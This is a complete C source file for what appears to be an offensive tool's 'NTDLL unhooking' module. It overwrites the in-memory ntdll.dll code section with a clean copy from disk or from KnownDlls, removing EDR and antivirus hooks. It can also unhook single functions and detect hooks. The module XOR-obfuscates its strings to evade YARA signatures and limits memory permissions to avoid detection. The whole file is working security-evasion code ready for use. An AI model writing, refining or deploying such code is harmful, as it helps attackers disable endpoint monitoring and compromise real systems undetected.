/**
 * NTDLL Unhooking Module for ZTL (Pure C Rewrite)
 *
 * Removes EDR/AV hooks from ntdll.dll by reading a clean copy
 * from disk and remapping the .text section over the hooked one.
 *
 * Technique: Fresh NTDLL Mapping
 * 1. Read clean ntdll.dll from C:\Windows\System32\ntdll.dll
 * 2. Parse PE headers to find .text section
 * 3. Get handle to hooked ntdll in memory
 * 4. Change memory protection to RW (NOT RWX)
 * 5. Overwrite hooked .text with clean .text
 * 6. Restore original memory protection
 *
 * R&D v2 improvements:
 * - PAGE_READWRITE instead of PAGE_EXECUTE_READWRITE during copy
 * - XOR-obfuscated path/module strings (anti-YARA)
 * - Rewritten as pure C (eliminates x86_64-w64-mingw32-g++ dependency)
 */

#ifdef _WIN32

#include <windows.h>
#include <winternl.h>
#include <string.h>

/* ---- String obfuscation ---- */
#define SXOR 0x5A

static char* uh_decrypt_str(const BYTE* enc, int len, char* buf) {
    for (int i = 0; i < len; i++)
        buf[i] = (char)(enc[i] ^ SXOR);
    buf[len] = '\0';
    return buf;
}

/* "ntdll.dll" */
static const BYTE ENC_UH_NTDLL[] = {0x34,0x2E,0x3E,0x36,0x36,0x76,0x3E,0x36,0x36};

/* "C:\Windows\System32\ntdll.dll"
   XOR each byte with 0x5A: */
static const BYTE ENC_NTDLL_PATH1[] = {
    0x19,0x7A,0x72,0x0D,0x37,0x34,0x3E,0x3D,0x2D,0x29,0x72,0x09,0x2F,0x29,0x2E,0x3F,
    0x37,0x69,0x68,0x72,0x34,0x2E,0x3E,0x36,0x36,0x76,0x3E,0x36,0x36
};

/* "C:\Windows\SysWOW64\ntdll.dll" */
static const BYTE ENC_NTDLL_PATH2[] = {
    0x19,0x7A,0x72,0x0D,0x37,0x34,0x3E,0x3D,0x2D,0x29,0x72,0x09,0x2F,0x29,0x0D,0x15,
    0x0D,0x6E,0x6C,0x72,0x34,0x2E,0x3E,0x36,0x36,0x76,0x3E,0x36,0x36
};

/* Global status */
static int g_unhook_status = 0;     /* 0=not done, 1=success, -1=failed */
static int g_functions_unhooked = 0;

/**
 * Read a file into a VirtualAlloc buffer.
 */
static LPVOID ReadFileToBuffer(const char* filePath, DWORD* outSize) {
    HANDLE hFile = CreateFileA(
        filePath, GENERIC_READ, FILE_SHARE_READ,
        NULL, OPEN_EXISTING, 0, NULL);

    if (hFile == INVALID_HANDLE_VALUE) return NULL;

    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE || fileSize == 0) {
        CloseHandle(hFile);
        return NULL;
    }

    LPVOID buffer = VirtualAlloc(NULL, fileSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        CloseHandle(hFile);
        return NULL;
    }

    DWORD bytesRead;
    if (!ReadFile(hFile, buffer, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        VirtualFree(buffer, 0, MEM_RELEASE);
        CloseHandle(hFile);
        return NULL;
    }

    CloseHandle(hFile);
    *outSize = fileSize;
    return buffer;
}

/**
 * Find .text section in a PE image.
 */
static PIMAGE_SECTION_HEADER FindTextSection(LPVOID peBase) {
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)peBase;
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)peBase + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) return NULL;

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);
    for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (memcmp(section->Name, ".text", 5) == 0) {
            return section;
        }
        section++;
    }
    return NULL;
}

/**
 * Main unhooking function - reads clean ntdll from disk.
 *
 * Returns:
 *   1 = Success
 *   0 = Already unhooked
 *  -1 = Failed to read ntdll from disk
 *  -2 = Failed to get ntdll handle
 *  -3 = Failed to find .text section
 *  -4 = Failed to change memory protection
 */
int unhook_ntdll(void) {
    if (g_unhook_status == 1) return 0;

    /* Step 1: Get handle to hooked ntdll in memory */
    char ntdll_name[16];
    uh_decrypt_str(ENC_UH_NTDLL, sizeof(ENC_UH_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) {
        g_unhook_status = -1;
        return -2;
    }

    /* Step 2: Read clean ntdll from disk — try multiple paths */
    char path_buf[64];
    LPVOID cleanNtdll = NULL;
    DWORD fileSize = 0;

    uh_decrypt_str(ENC_NTDLL_PATH1, sizeof(ENC_NTDLL_PATH1), path_buf);
    cleanNtdll = ReadFileToBuffer(path_buf, &fileSize);
    memset(path_buf, 0, sizeof(path_buf));

    if (!cleanNtdll) {
        uh_decrypt_str(ENC_NTDLL_PATH2, sizeof(ENC_NTDLL_PATH2), path_buf);
        cleanNtdll = ReadFileToBuffer(path_buf, &fileSize);
        memset(path_buf, 0, sizeof(path_buf));
    }

    if (!cleanNtdll) {
        g_unhook_status = -1;
        return -1;
    }

    /* Step 3: Find .text sections */
    PIMAGE_SECTION_HEADER cleanTextSection = FindTextSection(cleanNtdll);
    if (!cleanTextSection) {
        VirtualFree(cleanNtdll, 0, MEM_RELEASE);
        g_unhook_status = -1;
        return -3;
    }

    PIMAGE_SECTION_HEADER hookedTextSection = FindTextSection(hNtdll);
    if (!hookedTextSection) {
        VirtualFree(cleanNtdll, 0, MEM_RELEASE);
        g_unhook_status = -1;
        return -3;
    }

    /* Step 4: Calculate addresses */
    LPVOID cleanTextAddr = (LPVOID)((BYTE*)cleanNtdll + cleanTextSection->PointerToRawData);
    DWORD textSize = cleanTextSection->Misc.VirtualSize;
    LPVOID hookedTextAddr = (LPVOID)((BYTE*)hNtdll + hookedTextSection->VirtualAddress);

    /* Step 5: RW (NOT RWX) → copy → restore original protection */
    DWORD oldProtect, tmp;
    if (!VirtualProtect(hookedTextAddr, textSize, PAGE_READWRITE, &oldProtect)) {
        VirtualFree(cleanNtdll, 0, MEM_RELEASE);
        g_unhook_status = -1;
        return -4;
    }

    memcpy(hookedTextAddr, cleanTextAddr, textSize);
    VirtualProtect(hookedTextAddr, textSize, oldProtect, &tmp);

    VirtualFree(cleanNtdll, 0, MEM_RELEASE);
    g_unhook_status = 1;
    g_functions_unhooked = 1;
    return 1;
}

/**
 * Alternative: Unhook ntdll from KnownDlls (more stealthy).
 * Opens ntdll from \\KnownDlls\\ section object instead of reading from disk.
 */
int unhook_ntdll_from_knowndlls(void) {
    if (g_unhook_status == 1) return 0;

    char ntdll_name[16];
    uh_decrypt_str(ENC_UH_NTDLL, sizeof(ENC_UH_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) return -2;

    /* Resolve NT APIs for section operations */
    typedef NTSTATUS (NTAPI *pNtOpenSection)(
        PHANDLE SectionHandle, ACCESS_MASK DesiredAccess,
        POBJECT_ATTRIBUTES ObjectAttributes);

    typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(
        HANDLE SectionHandle, HANDLE ProcessHandle, PVOID* BaseAddress,
        ULONG_PTR ZeroBits, SIZE_T CommitSize, PLARGE_INTEGER SectionOffset,
        PSIZE_T ViewSize, DWORD InheritDisposition,
        ULONG AllocationType, ULONG Win32Protect);

    typedef VOID (NTAPI *pRtlInitUnicodeString)(
        PUNICODE_STRING DestinationString, PCWSTR SourceString);

    typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);

    pNtOpenSection NtOpenSection =
        (pNtOpenSection)GetProcAddress(hNtdll, "NtOpenSection");
    pNtMapViewOfSection NtMapViewOfSection =
        (pNtMapViewOfSection)GetProcAddress(hNtdll, "NtMapViewOfSection");
    pRtlInitUnicodeString RtlInitUnicodeString =
        (pRtlInitUnicodeString)GetProcAddress(hNtdll, "RtlInitUnicodeString");
    pNtUnmapViewOfSection NtUnmapViewOfSection =
        (pNtUnmapViewOfSection)GetProcAddress(hNtdll, "NtUnmapViewOfSection");

    if (!NtOpenSection || !NtMapViewOfSection || !RtlInitUnicodeString) return -5;

    UNICODE_STRING sectionName;
    OBJECT_ATTRIBUTES objAttr;
    RtlInitUnicodeString(&sectionName, L"\\KnownDlls\\ntdll.dll");
    InitializeObjectAttributes(&objAttr, &sectionName, OBJ_CASE_INSENSITIVE, NULL, NULL);

    HANDLE hSection = NULL;
    NTSTATUS status = NtOpenSection(&hSection,
        SECTION_MAP_READ | SECTION_MAP_EXECUTE, &objAttr);
    if (status != 0) return -6;

    PVOID cleanNtdll = NULL;
    SIZE_T viewSize = 0;
    status = NtMapViewOfSection(hSection, GetCurrentProcess(), &cleanNtdll,
        0, 0, NULL, &viewSize, 1 /*ViewShare*/, 0, PAGE_READONLY);
    CloseHandle(hSection);
    if (status != 0 || !cleanNtdll) return -7;

    PIMAGE_SECTION_HEADER cleanText = FindTextSection(cleanNtdll);
    PIMAGE_SECTION_HEADER hookedText = FindTextSection(hNtdll);

    if (!cleanText || !hookedText) {
        if (NtUnmapViewOfSection) NtUnmapViewOfSection(GetCurrentProcess(), cleanNtdll);
        return -3;
    }

    LPVOID cleanAddr = (LPVOID)((BYTE*)cleanNtdll + cleanText->VirtualAddress);
    LPVOID hookedAddr = (LPVOID)((BYTE*)hNtdll + hookedText->VirtualAddress);
    DWORD textSize = cleanText->Misc.VirtualSize;

    DWORD oldProtect, tmp;
    if (VirtualProtect(hookedAddr, textSize, PAGE_READWRITE, &oldProtect)) {
        memcpy(hookedAddr, cleanAddr, textSize);
        VirtualProtect(hookedAddr, textSize, oldProtect, &tmp);
        g_unhook_status = 1;
    }

    if (NtUnmapViewOfSection) NtUnmapViewOfSection(GetCurrentProcess(), cleanNtdll);
    return g_unhook_status == 1 ? 1 : -8;
}

/**
 * Unhook a single function by name.
 */
int unhook_single_function(const char* function_name) {
    if (!function_name) return -1;

    char ntdll_name[16];
    uh_decrypt_str(ENC_UH_NTDLL, sizeof(ENC_UH_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) return -2;

    BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, function_name);
    if (!funcAddr) return -3;

    char path_buf[64];
    uh_decrypt_str(ENC_NTDLL_PATH1, sizeof(ENC_NTDLL_PATH1), path_buf);
    DWORD fileSize;
    LPVOID cleanNtdll = ReadFileToBuffer(path_buf, &fileSize);
    memset(path_buf, 0, sizeof(path_buf));
    if (!cleanNtdll) return -4;

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)cleanNtdll;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)cleanNtdll + dosHeader->e_lfanew);

    const int STUB_SIZE = 32;
    DWORD funcOffset = (DWORD)(funcAddr - (BYTE*)hNtdll);

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (funcOffset >= section->VirtualAddress &&
            funcOffset < section->VirtualAddress + section->Misc.VirtualSize) {

            DWORD fileOffset = section->PointerToRawData + (funcOffset - section->VirtualAddress);
            BYTE* cleanFuncAddr = (BYTE*)cleanNtdll + fileOffset;

            DWORD oldProtect, tmp;
            if (VirtualProtect(funcAddr, STUB_SIZE, PAGE_READWRITE, &oldProtect)) {
                memcpy(funcAddr, cleanFuncAddr, STUB_SIZE);
                VirtualProtect(funcAddr, STUB_SIZE, oldProtect, &tmp);
                g_functions_unhooked++;
                VirtualFree(cleanNtdll, 0, MEM_RELEASE);
                return 1;
            }
            break;
        }
        section++;
    }

    VirtualFree(cleanNtdll, 0, MEM_RELEASE);
    return -5;
}

/**
 * Check if a function appears hooked.
 * Returns: 0=clean, 1=hooked, -1=error
 */
int check_if_hooked(const char* function_name) {
    if (!function_name) return -1;

    char ntdll_name[16];
    uh_decrypt_str(ENC_UH_NTDLL, sizeof(ENC_UH_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) return -1;

    BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, function_name);
    if (!funcAddr) return -1;

    /* Normal Nt* stub: 4C 8B D1 = mov r10, rcx */
    if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1)
        return 0;

    /* Common hook patterns: JMP rel32, JMP rel8, JMP/CALL indirect */
    if (funcAddr[0] == 0xE9 || funcAddr[0] == 0xEB || funcAddr[0] == 0xFF)
        return 1;

    return 1;  /* unknown prologue = probably hooked */
}

int get_unhook_status(void) {
    return g_unhook_status;
}

#else
/* Non-Windows stubs */
int unhook_ntdll(void)                          { return 0; }
int unhook_ntdll_from_knowndlls(void)           { return 0; }
int unhook_single_function(const char* fn)      { (void)fn; return 0; }
int check_if_hooked(const char* fn)             { (void)fn; return 0; }
int get_unhook_status(void)                     { return 0; }
#endif
